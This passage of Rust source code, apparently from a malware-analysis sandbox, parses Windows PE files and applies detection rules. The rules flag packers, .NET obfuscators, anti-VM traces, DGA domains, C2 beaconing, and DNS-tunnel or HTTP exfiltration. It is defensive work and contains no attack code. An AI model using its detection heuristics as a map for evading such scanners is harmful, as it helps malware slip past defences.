        .map(|s| (s.raw_ptr as usize).saturating_add(s.raw_size as usize))
        .max()
        .unwrap_or(header_limit as usize)
        .max(header_limit as usize)
        .min(bytes.len());
    let (overlay_bytes, overlay_entropy) = if bytes.len() > max_section_end {
        (
            (bytes.len() - max_section_end) as u64,
            shannon_entropy(&bytes[max_section_end..]),
        )
    } else {
        (0, 0.0)
    };

    let rwx_or_high_entropy =
        file_entropy >= 7.2 || sections.iter().any(|s| s.executable && s.entropy >= 7.2);
    let import_hash = compute_import_hash(&imports);
    let (rich_hash, rich_entries) = parse_rich_header(bytes, pe_off);
    let has_tls_callbacks = if let Some((dd_base, num_dd)) = dd_layout
        && num_dd >= 10
        && dd_base + 80 <= opt_end
    {
        let tls_rva = read_u32_le(bytes, dd_base + 72).unwrap_or(0);
        let tls_size = read_u32_le(bytes, dd_base + 76).unwrap_or(0);
        tls_rva != 0 && tls_size > 0
    } else {
        false
    };
    const PACKER_SECTIONS: &[&str] = &[
        "upx",
        ".aspack",
        ".adata",
        ".themida",
        ".vmp",
        ".mpress",
        ".enigma",
        ".petite",
        ".nsp",
        ".fsg",
        ".mew",
        ".pecompact",
    ];
    let packer_sections: Vec<String> = sections
        .iter()
        .filter(|s| {
            let lower = s.name.trim().to_ascii_lowercase();
            !lower.is_empty() && PACKER_SECTIONS.iter().any(|p| lower.starts_with(p))
        })
        .map(|s| s.name.clone())
        .collect();
    let timestomp_hint = compile_timestamp.and_then(|ts| {
        if ts == 0x2a42_5e19 {
            Some("Delphi classic forged timestamp (0x2a425e19)".to_string())
        } else if ts < 788_918_400 {
            Some(format!("Pre-1995 suspicious timestamp ({ts})"))
        } else if ts > 2_051_222_400 {
            Some(format!("Future (>2035) forged timestamp ({ts})"))
        } else {
            None
        }
    });

    let version_info = extract_pe_version_info(bytes, &sections, &spans);
    let is_dotnet = if let Some((dd_base, num_dd)) = dd_layout
        && num_dd >= 15
        && dd_base + 120 <= opt_end
    {
        let clr_rva = read_u32_le(bytes, dd_base + 112).unwrap_or(0);
        let clr_size = read_u32_le(bytes, dd_base + 116).unwrap_or(0);
        clr_rva != 0 && clr_size > 0
    } else {
        false
    };

    PeMetadata {
        is_pe: true,
        arch,
        is_dll,
        subsystem,
        file_entropy,
        high_entropy_packed_hint: rwx_or_high_entropy,
        sections,
        compile_timestamp,
        pdb_path,
        imports,
        import_hash,
        export_dll_name,
        exports,
        has_authenticode,
        overlay_bytes,
        overlay_entropy,
        rich_hash,
        rich_entries,
        has_tls_callbacks,
        packer_sections,
        timestomp_hint,
        version_info,
        is_dotnet,
    }
}

/// Safely extract UTF-16LE `StringFileInfo` metadata (`VS_VERSION_INFO`) from `.rsrc` or small PEs.
fn extract_pe_version_info(
    bytes: &[u8],
    sections: &[PeSectionInfo],
    spans: &[RawSectionSpan],
) -> Option<PeVersionInfo> {
    let slice: &[u8] = if let Some((_, span)) = sections
        .iter()
        .zip(spans.iter())
        .find(|(s, _)| s.name.eq_ignore_ascii_case(".rsrc"))
    {
        let start = (span.raw_ptr as usize).min(bytes.len());
        let len = (span.raw_size as usize).min(2 * 1024 * 1024);
        let end = start.saturating_add(len).min(bytes.len());
        &bytes[start..end]
    } else if bytes.len() <= 256 * 1024 {
        bytes
    } else {
        return None;
    };

    let info = PeVersionInfo {
        company_name: read_version_string(slice, "CompanyName"),
        file_description: read_version_string(slice, "FileDescription"),
        original_filename: read_version_string(slice, "OriginalFilename"),
        product_name: read_version_string(slice, "ProductName"),
        file_version: read_version_string(slice, "FileVersion"),
    };
    (!info.is_empty()).then_some(info)
}

fn read_version_string(slice: &[u8], key: &str) -> Option<String> {
    let mut key_utf16 = Vec::with_capacity((key.len() + 1) * 2);
    for unit in key.encode_utf16() {
        key_utf16.extend_from_slice(&unit.to_le_bytes());
    }
    key_utf16.extend_from_slice(&[0u8, 0u8]);

    let mut search_from = 0usize;
    while search_from + key_utf16.len() <= slice.len() {
        let Some(rel) = slice[search_from..]
            .windows(key_utf16.len())
            .position(|w| w == key_utf16.as_slice())
        else {
            break;
        };
        let key_off = search_from + rel;
        search_from = key_off + 2;

        // Inside a real VS_VERSION_INFO String struct, 6 bytes precede szKey:
        // wLength (u16), wValueLength (u16), wType (u16 = 1 for text).
        let mut max_units = 160usize;
        if key_off >= 6
            && let (Some(w_val_len), Some(w_type)) = (
                read_u16_le(slice, key_off - 4),
                read_u16_le(slice, key_off - 2),
            )
            && w_type == 1
        {
            if w_val_len == 0 {
                return None;
            }
            max_units = (w_val_len as usize).min(160);
        }

        let mut val_off = key_off + key_utf16.len();
        if val_off + 2 <= slice.len() && slice[val_off] == 0 && slice[val_off + 1] == 0 {
            val_off += 2;
        }
        let mut units = Vec::new();
        while units.len() < max_units && val_off + 2 <= slice.len() {
            let u = u16::from_le_bytes([slice[val_off], slice[val_off + 1]]);
            if u == 0 {
                break;
            }
            units.push(u);
            val_off += 2;
        }
        if units.is_empty() {
            continue;
        }
        let text = String::from_utf16_lossy(&units);
        let clean: String = text.chars().filter(|c| !c.is_control()).collect();
        let trimmed = clean.trim();
        if !trimmed.is_empty() && trimmed.chars().all(|c| !c.is_control() && c != '\u{fffd}') {
            return Some(trimmed.to_string());
        }
    }
    None
}

/// Parse DOS stub PE Rich Header (`DanS` .. `Rich` + XOR key) safely and hash decrypted payload.
fn parse_rich_header(bytes: &[u8], pe_off: usize) -> (Option<String>, Vec<PeRichEntry>) {
    let search_end = pe_off.min(bytes.len()).min(0x4000);
    if search_end <= 0x48 {
        return (None, Vec::new());
    }
    let Some(rel_rich) = bytes[0x40..search_end - 4]
        .windows(4)
        .position(|w| w == b"Rich")
    else {
        return (None, Vec::new());
    };
    let rich_pos = 0x40 + rel_rich;
    let Some(xor_key) = read_u32_le(bytes, rich_pos + 4) else {
        return (None, Vec::new());
    };

    let dans_magic_enc = u32::from_le_bytes(*b"DanS") ^ xor_key;
    let mut dans_pos = None;
    let mut scan = rich_pos.saturating_sub(4);
    while scan >= 0x40 {
        if read_u32_le(bytes, scan) == Some(dans_magic_enc) {
            dans_pos = Some(scan);
            break;
        }
        if scan < 4 {
            break;
        }
        scan -= 4;
    }
    let Some(start) = dans_pos else {
        return (None, Vec::new());
    };
    if rich_pos < start + 16 {
        return (None, Vec::new());
    }

    let enc = &bytes[start..rich_pos];
    let mut decrypted = Vec::with_capacity(enc.len());
    for chunk in enc.as_chunks::<4>().0 {
        let plain = u32::from_le_bytes(*chunk) ^ xor_key;
        decrypted.extend_from_slice(&plain.to_le_bytes());
    }
    let rich_hash = Some(encode_hex(&Sha256::digest(&decrypted)));

    let mut entries = Vec::new();
    for pair in decrypted[16..].as_chunks::<8>().0.iter().take(64) {
        let comp_id = u32::from_le_bytes([pair[0], pair[1], pair[2], pair[3]]);
        let count = u32::from_le_bytes([pair[4], pair[5], pair[6], pair[7]]);
        let prod_id = (comp_id >> 16) as u16;
        let build_id = (comp_id & 0xffff) as u16;
        if prod_id != 0 || count != 0 {
            entries.push(PeRichEntry {
                prod_id,
                build_id,
                count,
            });
        }
    }
    (rich_hash, entries)
}

/// Parse PE Data Directory `[0]` Export Address Table (EAT) safely within file bounds.
fn parse_exports(
    bytes: &[u8],
    spans: &[RawSectionSpan],
    header_limit: u32,
    export_rva: u32,
) -> (Option<String>, Vec<String>) {
    let Some(dir_off) = rva_to_offset(spans, header_limit, export_rva, bytes.len()) else {
        return (None, Vec::new());
    };
    if dir_off + 40 > bytes.len() {
        return (None, Vec::new());
    }
    let name_rva = read_u32_le(bytes, dir_off + 12).unwrap_or(0);
    let dll_name = if name_rva != 0 {
        rva_to_offset(spans, header_limit, name_rva, bytes.len())
            .and_then(|off| read_cstr_bounded(bytes, off, 128))
    } else {
        None
    };
    let num_names = read_u32_le(bytes, dir_off + 24).unwrap_or(0).min(128) as usize;
    let addr_of_names_rva = read_u32_le(bytes, dir_off + 32).unwrap_or(0);
    let mut exports = Vec::with_capacity(num_names);
    if num_names > 0
        && addr_of_names_rva != 0
        && let Some(names_off) = rva_to_offset(spans, header_limit, addr_of_names_rva, bytes.len())
    {
        for i in 0..num_names {
            let Some(entry_off) = names_off.checked_add(i * 4) else {
                break;
            };
            let Some(fn_rva) = read_u32_le(bytes, entry_off) else {
                break;
            };
            if let Some(fn_off) = rva_to_offset(spans, header_limit, fn_rva, bytes.len())
                && let Some(fn_name) = read_cstr_bounded(bytes, fn_off, 128)
            {
                exports.push(fn_name);
            }
        }
    }
    (dll_name, exports)
}

/// Computes a deterministic SHA-256 import hash over normalized `dll.function` pairs.
fn compute_import_hash(imports: &[PeImportDll]) -> Option<String> {
    let mut tokens = Vec::new();
    for dll_entry in imports {
        let lower_dll = dll_entry.dll.trim().to_ascii_lowercase();
        let stem = lower_dll
            .strip_suffix(".dll")
            .or_else(|| lower_dll.strip_suffix(".sys"))
            .or_else(|| lower_dll.strip_suffix(".ocx"))
            .unwrap_or(&lower_dll);
        if stem.is_empty() {
            continue;
        }
        for func in &dll_entry.functions {
            let trimmed = func.trim().to_ascii_lowercase();
            if !trimmed.is_empty() {
                tokens.push(format!("{stem}.{trimmed}"));
            }
        }
    }
    if tokens.is_empty() {
        return None;
    }
    let digest = Sha256::digest(tokens.join(",").as_bytes());
    Some(encode_hex(&digest))
}

fn rva_to_offset(
    spans: &[RawSectionSpan],
    header_limit: u32,
    rva: u32,
    file_len: usize,
) -> Option<usize> {
    for span in spans {
        if rva >= span.virtual_address {
            let delta = rva - span.virtual_address;
            if delta < span.raw_size {
                let off = span.raw_ptr.checked_add(delta)? as usize;
                if off < file_len {
                    return Some(off);
                }
            }
        }
    }
    if rva < header_limit && (rva as usize) < file_len {
        return Some(rva as usize);
    }
    None
}

fn read_cstr_bounded(bytes: &[u8], offset: usize, max_len: usize) -> Option<String> {
    if offset >= bytes.len() {
        return None;
    }
    let slice = &bytes[offset..bytes.len().min(offset + max_len)];
    let mut end = 0usize;
    while end < slice.len() {
        let b = slice[end];
        if b == 0 {
            break;
        }
        if !(0x20..=0x7e).contains(&b) {
            return None;
        }
        end += 1;
    }
    if end == 0 {
        return None;
    }
    std::str::from_utf8(&slice[..end]).ok().map(str::to_string)
}

fn parse_imports(
    bytes: &[u8],
    spans: &[RawSectionSpan],
    header_limit: u32,
    import_rva: u32,
    is_pe32_plus: bool,
) -> Vec<PeImportDll> {
    let Some(base_off) = rva_to_offset(spans, header_limit, import_rva, bytes.len()) else {
        return Vec::new();
    };
    let mut dlls = Vec::new();
    let mut total_funcs = 0usize;

    for idx in 0..64usize {
        if total_funcs >= 512 {
            break;
        }
        let Some(desc_off) = base_off.checked_add(idx * 20) else {
            break;
        };
        if desc_off + 20 > bytes.len() {
            break;
        }
        let orig_first_thunk = read_u32_le(bytes, desc_off).unwrap_or(0);
        let name_rva = read_u32_le(bytes, desc_off + 12).unwrap_or(0);
        let first_thunk = read_u32_le(bytes, desc_off + 16).unwrap_or(0);
        if orig_first_thunk == 0 && name_rva == 0 && first_thunk == 0 {
            break;
        }

        let Some(name_off) = rva_to_offset(spans, header_limit, name_rva, bytes.len()) else {
            continue;
        };
        let Some(dll) = read_cstr_bounded(bytes, name_off, 128) else {
            continue;
        };

        let mut functions = Vec::new();
        let thunk_rva = if orig_first_thunk != 0 {
            orig_first_thunk
        } else {
            first_thunk
        };
        if thunk_rva != 0
            && let Some(thunk_base) = rva_to_offset(spans, header_limit, thunk_rva, bytes.len())
        {
            let stride = if is_pe32_plus { 8 } else { 4 };
            for t_idx in 0..128usize {
                if total_funcs >= 512 {
                    break;
                }
                let Some(t_off) = thunk_base.checked_add(t_idx * stride) else {
                    break;
                };
                let val = if is_pe32_plus {
                    read_u64_le(bytes, t_off)
                } else {
                    read_u32_le(bytes, t_off).map(u64::from)
                };
                let Some(thunk_val) = val else {
                    break;
                };
                if thunk_val == 0 {
                    break;
                }
                let is_ordinal = if is_pe32_plus {
                    (thunk_val & (1u64 << 63)) != 0
                } else {
                    (thunk_val & 0x8000_0000) != 0
                };
                if is_ordinal {
                    functions.push(format!("Ordinal#{}", thunk_val & 0xffff));
                    total_funcs += 1;
                } else {
                    let hint_name_rva = (thunk_val & 0x7fff_ffff) as u32;
                    if let Some(hn_off) =
                        rva_to_offset(spans, header_limit, hint_name_rva, bytes.len())
                        && let Some(fn_name) = read_cstr_bounded(bytes, hn_off + 2, 128)
                    {
                        functions.push(fn_name);
                        total_funcs += 1;
                    }
                }
            }
        }
        dlls.push(PeImportDll { dll, functions });
    }
    dlls
}

fn parse_pdb_path(
    bytes: &[u8],
    spans: &[RawSectionSpan],
    header_limit: u32,
    dd_layout: Option<(usize, u32)>,
    opt_end: usize,
) -> Option<String> {
    if let Some((dd_base, num_dd)) = dd_layout
        && num_dd >= 7
        && dd_base + 56 <= opt_end
    {
        let debug_rva = read_u32_le(bytes, dd_base + 48).unwrap_or(0);
        let debug_size = read_u32_le(bytes, dd_base + 52).unwrap_or(0);
        if debug_rva != 0
            && debug_size >= 28
            && let Some(dbg_base) = rva_to_offset(spans, header_limit, debug_rva, bytes.len())
        {
            let entries = ((debug_size as usize) / 28).min(8);
            for i in 0..entries {
                let off = dbg_base + i * 28;
                if off + 28 > bytes.len() {
                    break;
                }
                let dbg_type = read_u32_le(bytes, off + 12).unwrap_or(0);
                let ptr_raw = read_u32_le(bytes, off + 24).unwrap_or(0) as usize;
                if dbg_type == 2
                    && ptr_raw + 25 <= bytes.len()
                    && &bytes[ptr_raw..ptr_raw + 4] == b"RSDS"
                    && let Some(pdb) = read_cstr_bounded(bytes, ptr_raw + 24, 260)
                {
                    return Some(pdb);
                }
            }
        }
    }
    None
}

fn read_u16_le(bytes: &[u8], offset: usize) -> Option<u16> {
    let slice: [u8; 2] = bytes.get(offset..offset + 2)?.try_into().ok()?;
    Some(u16::from_le_bytes(slice))
}

fn read_u32_le(bytes: &[u8], offset: usize) -> Option<u32> {
    let slice: [u8; 4] = bytes.get(offset..offset + 4)?.try_into().ok()?;
    Some(u32::from_le_bytes(slice))
}

fn read_u64_le(bytes: &[u8], offset: usize) -> Option<u64> {
    let slice: [u8; 8] = bytes.get(offset..offset + 8)?.try_into().ok()?;
    Some(u64::from_le_bytes(slice))
}

fn extract_ja3_hash(detail: &str) -> Option<String> {
    let idx = detail.find("ja3_hash=")?;
    let candidate = detail[idx + 9..]
        .split([' ', ']'])
        .next()
        .unwrap_or("")
        .trim();
    if candidate.len() == 32 && candidate.bytes().all(|b| b.is_ascii_hexdigit()) {
        Some(candidate.to_ascii_lowercase())
    } else {
        None
    }
}

fn collect_telemetry_iocs(events: &[TelemetryEvent], extra_mutexes: &[String]) -> ExtractedIocs {
    let mut domains = BTreeSet::new();
    let mut network_endpoints = BTreeSet::new();
    let mut dropped_files = BTreeSet::new();
    let mut registry_keys = BTreeSet::new();
    let mut commands = BTreeSet::new();
    let mut http_requests = BTreeSet::new();
    let mut ja3_hashes = BTreeSet::new();
    let mut mutexes_and_pipes: BTreeSet<String> = extra_mutexes.iter().cloned().collect();

    for ev in events {
        extract_mutex_and_pipe_tokens(&ev.detail, &mut mutexes_and_pipes);
        match ev.kind {
            EventKind::ProcessStart => {
                commands.insert(ev.detail.clone());
            }
            EventKind::FileWrite => {
                dropped_files.insert(ev.detail.clone());
            }
            EventKind::RegistryWrite => {
                registry_keys.insert(ev.detail.clone());
            }
            EventKind::DnsQuery => {
                domains.insert(ev.detail.clone());
            }
            EventKind::NetworkConnection => {
                network_endpoints.insert(ev.detail.clone());
                if ev.detail.starts_with("http ") {
                    http_requests.insert(ev.detail.clone());
                }
                if let Some(ja3) = extract_ja3_hash(&ev.detail) {
                    ja3_hashes.insert(ja3);
                }
            }
        }
    }

    ExtractedIocs {
        domains: domains.into_iter().collect(),
        network_endpoints: network_endpoints.into_iter().collect(),
        dropped_files: dropped_files.into_iter().collect(),
        registry_keys: registry_keys.into_iter().collect(),
        commands: commands.into_iter().collect(),
        http_requests: http_requests.into_iter().collect(),
        ja3_hashes: ja3_hashes.into_iter().collect(),
        mutexes_and_pipes: mutexes_and_pipes.into_iter().collect(),
    }
}

/// Evaluate static PE traits + dynamic telemetry events into behavioral findings, IOCs, and risk score.
pub fn analyze_telemetry(
    case_id: &str,
    sample_sha256: &str,
    sample_bytes: &[u8],
    events: &[TelemetryEvent],
) -> AnalysisReport {
    let static_pe = Some(inspect_pe_bytes(sample_bytes));
    let mut findings = Vec::new();
    let static_ind = if sample_bytes.starts_with(b"Microsoft C/C++ MSF") {
        None
    } else {
        Some(extract_static_indicators(sample_bytes))
    };

    if let Some(pe) = &static_pe
        && pe.is_pe
        && pe.high_entropy_packed_hint
    {
        findings.push(BehavioralFinding {
            rule_id: "KDX-STAT-001".to_string(),
            title: "Yüksek Entropili / Paketlenmiş PE Yapısı".to_string(),
            mitre_technique: "T1027.002 (Software Packing)".to_string(),
            severity: Severity::Medium,
            evidence: vec![format!("file_entropy={:.2}", pe.file_entropy)],
        });
    }

    if let Some(pe) = &static_pe
        && pe.sections.iter().any(|s| s.executable && s.writable)
    {
        findings.push(BehavioralFinding {
            rule_id: "KDX-STAT-002".to_string(),
            title: "Hem Yazılabilir Hem Çalıştırılabilir (RWX) PE Section".to_string(),
            mitre_technique: "T1027 (Obfuscated Files or Information)".to_string(),
            severity: Severity::Medium,
            evidence: pe
                .sections
                .iter()
                .filter(|s| s.executable && s.writable)
                .map(|s| format!("section={} entropy={:.2}", s.name, s.entropy))
                .collect(),
        });
    }

    if let Some(pe) = &static_pe
        && pe.is_pe
    {
        let ind = extract_static_indicators(sample_bytes);
        let mut hit_set: std::collections::BTreeSet<String> = ind
            .suspicious_apis
            .iter()
            .filter(|api| HIGH_SIGNAL_OFFENSIVE_APIS.contains(&api.as_str()))
            .cloned()
            .collect();
        for dll in &pe.imports {
            for func in &dll.functions {
                if let Some(&exact) = HIGH_SIGNAL_OFFENSIVE_APIS
                    .iter()
                    .find(|&&kw| func.eq_ignore_ascii_case(kw))
                {
                    hit_set.insert(exact.to_string());
                } else if let Some(&pref) = HIGH_SIGNAL_OFFENSIVE_APIS.iter().find(|&&kw| {
                    func.strip_suffix('A')
                        .or_else(|| func.strip_suffix('W'))
                        .is_some_and(|stem| stem.eq_ignore_ascii_case(kw))
                }) {
                    hit_set.insert(pref.to_string());
                }
            }
        }
        let offensive_hits: Vec<String> = hit_set.into_iter().collect();
        if offensive_hits.len() >= 2 {
            findings.push(BehavioralFinding {
                rule_id: "KDX-STAT-003".to_string(),
                title: "Yüksek Riskli Win32 / Enjeksiyon veya Kripto API İzleri".to_string(),
                mitre_technique: "T1106 (Native API)".to_string(),
                severity: Severity::Medium,
                evidence: offensive_hits,
            });
        }

        let external_urls: Vec<String> = ind
            .urls
            .iter()
            .filter(|u| !is_benign_toolchain_url(u))
            .cloned()
            .collect();
        if !external_urls.is_empty() {
            findings.push(BehavioralFinding {
                rule_id: "KDX-STAT-004".to_string(),
                title: "PE İçinde Gömülü Harici C2 / İndirme URL'leri".to_string(),
                mitre_technique: "T1071 (Application Layer Protocol)".to_string(),
                severity: Severity::Low,
                evidence: external_urls,
            });
        }

        if pe.overlay_bytes >= 32_768 && pe.overlay_entropy >= 7.2 {
            findings.push(BehavioralFinding {
                rule_id: "KDX-STAT-005".to_string(),
                title: "Yüksek Entropili PE Overlay / Gömülü Yük".to_string(),
                mitre_technique: "T1027.009 (Embedded Payloads)".to_string(),
                severity: Severity::Medium,
                evidence: vec![format!(
                    "overlay_bytes={}, overlay_entropy={:.2}",
                    pe.overlay_bytes, pe.overlay_entropy
                )],
            });
        }

        let mut evasion_hits = BTreeSet::new();
        for &indicator in ANTI_VM_EVASION_INDICATORS {
            if bytes_contain_ascii_ci(sample_bytes, indicator.as_bytes()) {
                evasion_hits.insert(indicator.to_string());
            }
        }
        for dll in &pe.imports {
            for func in &dll.functions {
                if let Some(&matched) = ANTI_VM_EVASION_INDICATORS
                    .iter()
                    .find(|&&ind| func.eq_ignore_ascii_case(ind))
                {
                    evasion_hits.insert(matched.to_string());
                }
            }
        }
        if evasion_hits.len() >= 2 {
            findings.push(BehavioralFinding {
                rule_id: "KDX-STAT-006".to_string(),
                title: "Anti-VM / Anti-Debug Kaçınma İzleri".to_string(),
                mitre_technique: "T1497.001 (System Checks)".to_string(),
                severity: Severity::Medium,
                evidence: evasion_hits.into_iter().collect(),
            });
        }

        let mut pe_anomalies = Vec::new();
        if !pe.packer_sections.is_empty() {
            pe_anomalies.push(format!(
                "packer sections: {}",
                pe.packer_sections.join(", ")
            ));
        }
        if let Some(hint) = &pe.timestomp_hint {
            pe_anomalies.push(hint.clone());
        }
        if pe.has_tls_callbacks
            && (pe.high_entropy_packed_hint
                || !pe.packer_sections.is_empty()
                || pe.timestomp_hint.is_some())
        {
            pe_anomalies
                .push("TLS Callback Directory present alongside packed/anomalous PE".to_string());
        }
        if !pe_anomalies.is_empty() {
            findings.push(BehavioralFinding {
                rule_id: "KDX-STAT-007".to_string(),
                title: "PE Anomalisi: TLS Callback / Packer / Timestomp".to_string(),
                mitre_technique: "T1027 (Obfuscated Files or Information)".to_string(),
                severity: Severity::Medium,
                evidence: pe_anomalies,
            });
        }

        if pe.is_dotnet {
            const DOTNET_OBFUSCATORS: &[&str] = &[
                "ConfuserEx",
                "SmartAssembly",
                "Babel.Obfuscator",
                ".NET Reactor",
                "Eazfuscator",
                "DeepSeaObfuscator",
            ];
            let obfuscator_hits: Vec<String> = DOTNET_OBFUSCATORS
                .iter()
                .filter(|m| bytes_contain_ascii_ci(sample_bytes, m.as_bytes()))
                .map(|m| format!("Managed .NET CLR + {m}"))
                .collect();
            if !obfuscator_hits.is_empty() {
                findings.push(BehavioralFinding {
                    rule_id: "KDX-STAT-008".to_string(),
                    title: "Korunmuş / Obfuscated .NET veya Betik Yükü".to_string(),
                    mitre_technique: "T1027 (Obfuscated Files or Information)".to_string(),
                    severity: Severity::Medium,
                    evidence: obfuscator_hits,
                });
            }
        }

        if let Some(ind) = &static_ind {
            let cipher_hits: Vec<String> = ind
                .crypto_constants
                .iter()
                .filter(|c| *c != "SHA-256 Constants")
                .cloned()
                .collect();
            if !cipher_hits.is_empty() {
                findings.push(BehavioralFinding {
                    rule_id: "KDX-STAT-010".to_string(),
                    title: "Gömülü Simetrik Şifreleme Sabiti (AES / ChaCha20)".to_string(),
                    mitre_technique: "T1486 (Data Encrypted for Impact)".to_string(),
                    severity: Severity::High,
                    evidence: cipher_hits,
                });
            }
        }
    }

    let mut decoded_commands = Vec::new();
    if static_pe.as_ref().is_none_or(|pe| !pe.is_pe) {
        analyze_non_pe_script(sample_bytes, &mut findings, &mut decoded_commands);
    }
    if let Some(sig_finding) = scan_static_signatures(sample_bytes) {
        findings.push(sig_finding);
    }

    let extra_mutexes = static_ind
        .as_ref()
        .map_or(&[][..], |ind| ind.mutex_and_pipe_hints.as_slice());
    let iocs = collect_telemetry_iocs(events, extra_mutexes);

    finalize_analysis_report(
        case_id.to_string(),
        sample_sha256.to_string(),
        sample_bytes.len(),
        static_pe,
        findings,
        decoded_commands,
        iocs,
        events,
        Vec::new(),
        Vec::new(),
        None,
    )
}

/// Re-evaluate an existing archived/completed run against current `rules/` (including custom rules) without re-running VM telemetry.
pub fn reevaluate_report(existing: &AnalysisReport, events: &[TelemetryEvent]) -> AnalysisReport {
    let static_findings: Vec<BehavioralFinding> = existing
        .findings
        .iter()
        .filter(|f| f.rule_id.starts_with("KDX-STAT-"))
        .cloned()
        .collect();
    let static_decoded: Vec<DecodedPayload> = existing
        .decoded_commands
        .iter()
        .filter(|d| d.source == "script-static-encoded-command")
        .cloned()
        .collect();
    let iocs = collect_telemetry_iocs(events, &existing.iocs.mutexes_and_pipes);

    finalize_analysis_report(
        existing.case_id.clone(),
        existing.sample_sha256.clone(),
        existing.sample_size_bytes,
        existing.static_pe.clone(),
        static_findings,
        static_decoded,
        iocs,
        events,
        existing.screenshots.clone(),
        existing.quarantined_artifacts.clone(),
        existing.suite_correlation.clone(),
    )
}

#[allow(clippy::too_many_arguments)]
fn finalize_analysis_report(
    case_id: String,
    sample_sha256: String,
    sample_size_bytes: usize,
    static_pe: Option<PeMetadata>,
    mut findings: Vec<BehavioralFinding>,
    mut decoded_commands: Vec<DecodedPayload>,
    iocs: ExtractedIocs,
    events: &[TelemetryEvent],
    screenshots: Vec<String>,
    quarantined_artifacts: Vec<QuarantinedArtifact>,
    suite_correlation: Option<SuiteCorrelation>,
) -> AnalysisReport {
    for dc in decode_encoded_commands(events) {
        if !decoded_commands
            .iter()
            .any(|existing| existing.decoded_text == dc.decoded_text)
        {
            decoded_commands.push(dc);
        }
    }

    let extra_rules_dir = Path::new("rules");
    let loaded_rules = rules::load_rules(extra_rules_dir.is_dir().then_some(extra_rules_dir));
    findings.extend(rules::evaluate_dynamic_rules(&loaded_rules, events));

    if !decoded_commands.is_empty() {
        let synthetic_events: Vec<TelemetryEvent> = decoded_commands
            .iter()
            .map(|dc| {
                TelemetryEvent::new_now(
                    EventKind::ProcessStart,
                    dc.decoded_text.clone(),
                    kinedex_protocol::TelemetrySource::GuestAgent,
                )
            })
            .collect();
        for decoded_finding in rules::evaluate_dynamic_rules(&loaded_rules, &synthetic_events) {
            if let Some(existing) = findings
                .iter_mut()
                .find(|f| f.rule_id == decoded_finding.rule_id)
            {
                for item in decoded_finding.evidence {
                    if !existing.evidence.contains(&item) {
                        existing.evidence.push(item);
                    }
                }
            } else {
                findings.push(decoded_finding);
            }
        }
    }

    let dga_hits: Vec<String> = iocs
        .domains
        .iter()
        .filter(|d| is_likely_dga_domain(d))
        .cloned()
        .collect();
    if !dga_hits.is_empty() {
        findings.push(BehavioralFinding {
            rule_id: "KDX-NET-002".to_string(),
            title: "Algoritmik (DGA) Alan Adı İletişim Girişimi".to_string(),
            mitre_technique: "T1568.002 (Domain Generation Algorithms)".to_string(),
            severity: Severity::High,
            evidence: dga_hits,
        });
    }

    let mut net_total = 0usize;
    let mut net_counts: std::collections::BTreeMap<(bool, &str), usize> =
        std::collections::BTreeMap::new();
    for ev in events {
        if matches!(ev.kind, EventKind::DnsQuery | EventKind::NetworkConnection) {
            net_total += 1;
            let is_dns = ev.kind == EventKind::DnsQuery;
            *net_counts.entry((is_dns, ev.detail.as_str())).or_insert(0) += 1;
        }
    }
    if net_total >= 5 {
        let repeated: Vec<String> = net_counts
            .into_iter()
            .filter(|(_, count)| *count >= 3)
            .map(|((is_dns, detail), count)| {
                let prefix = if is_dns { "DNS" } else { "NET" };
                format!("{prefix}: {detail} (x{count})")
            })
            .collect();
        if !repeated.is_empty() {
            findings.push(BehavioralFinding {
                rule_id: "KDX-NET-003".to_string(),
                title: "Tekrarlayan C2 Beaconing / Periyodik Ağ İletişimi".to_string(),
                mitre_technique: "T1071 (Application Layer Protocol)".to_string(),
                severity: Severity::Medium,
                evidence: repeated,
            });
        }
    }

    let mut exfil_hits = Vec::new();
    for ev in events {
        if ev.kind == EventKind::DnsQuery {
            let left = ev.detail.trim().split('.').next().unwrap_or("");
            if ev.detail.len() >= 48 && left.len() >= 28 && shannon_entropy(left.as_bytes()) >= 3.5
            {
                let item = format!("DNS Tunneling: {}", ev.detail);
                if !exfil_hits.contains(&item) {
                    exfil_hits.push(item);
                }
            }
        } else if ev.kind == EventKind::NetworkConnection {
            let is_txt = ev.detail.starts_with("dns-qtype:TXT:");
            let is_post_body = ev.detail.starts_with("http POST ") && ev.detail.contains("; body=");
            if (is_txt || is_post_body) && !exfil_hits.contains(&ev.detail) {
                exfil_hits.push(ev.detail.clone());
            }
        }
    }
    if !exfil_hits.is_empty() {
        findings.push(BehavioralFinding {
            rule_id: "KDX-NET-004".to_string(),
            title: "Şüpheli DNS Tüneli / HTTP Veri Sızdırma (Exfiltration)".to_string(),
            mitre_technique: "T1048 (Exfiltration Over Alternative Protocol)".to_string(),
            severity: Severity::High,
            evidence: exfil_hits,
        });
    }

    let raw_score: u16 = findings.iter().map(|f| f.severity.weight() as u16).sum();
    let risk_score = raw_score.min(100) as u8;
    let verdict = verdict_for_score(risk_score);
    let kill_chain = build_kill_chain(&findings);
    let score_breakdown: Vec<ScoreContribution> = findings
        .iter()
        .map(|f| ScoreContribution {
            rule_id: f.rule_id.clone(),
            category: if f.rule_id.starts_with("KDX-STAT-") {
                "static".to_string()
            } else if f.rule_id.starts_with("KDX-NET-") {
                "network".to_string()
            } else {
                "dynamic".to_string()
            },
            severity: f.severity,
            weight: f.severity.weight(),
            mitre_technique: f.mitre_technique.clone(),
        })
        .collect();
    let mut report = AnalysisReport {
        case_id,
        sample_sha256,
        sample_size_bytes,
        risk_score,
        verdict,
        static_pe,
        findings,
        iocs,
        total_events: events.len(),
        suite_correlation,
        screenshots,
        decoded_commands,
        quarantined_artifacts,
        tags: Vec::new(),
        kill_chain,
        score_breakdown,
    };
    report.tags = derive_behavioral_tags(
        &report.findings,
        &report.decoded_commands,
        &report.quarantined_artifacts,
    );
    report
}

/// Map a MITRE ATT&CK technique identifier (e.g. `T1059.001 (PowerShell)`) to a canonical Kill-Chain tactic.
pub fn classify_mitre_tactic(technique: &str) -> &'static str {
    let code = technique.split_whitespace().next().unwrap_or(technique);
    if code.starts_with("T1059")
        || code.starts_with("T1106")
        || code.starts_with("T1047")
        || code.starts_with("T1218")
    {
        "Execution"
    } else if code.starts_with("T1547")
        || code.starts_with("T1546")
        || code.starts_with("T1543")
        || code.starts_with("T1053")
    {
        "Persistence"
    } else if code.starts_with("T1027")
        || code.starts_with("T1562")
        || code.starts_with("T1070")
        || code.starts_with("T1564")
        || code.starts_with("T1497")
    {
        "Defense Evasion"
    } else if code.starts_with("T1003") {
        "Credential Access"
    } else if code.starts_with("T1033") || code.starts_with("T1087") {
        "Discovery"
    } else if code.starts_with("T1021") {
        "Lateral Movement"
    } else if code.starts_with("T1071")
        || code.starts_with("T1105")
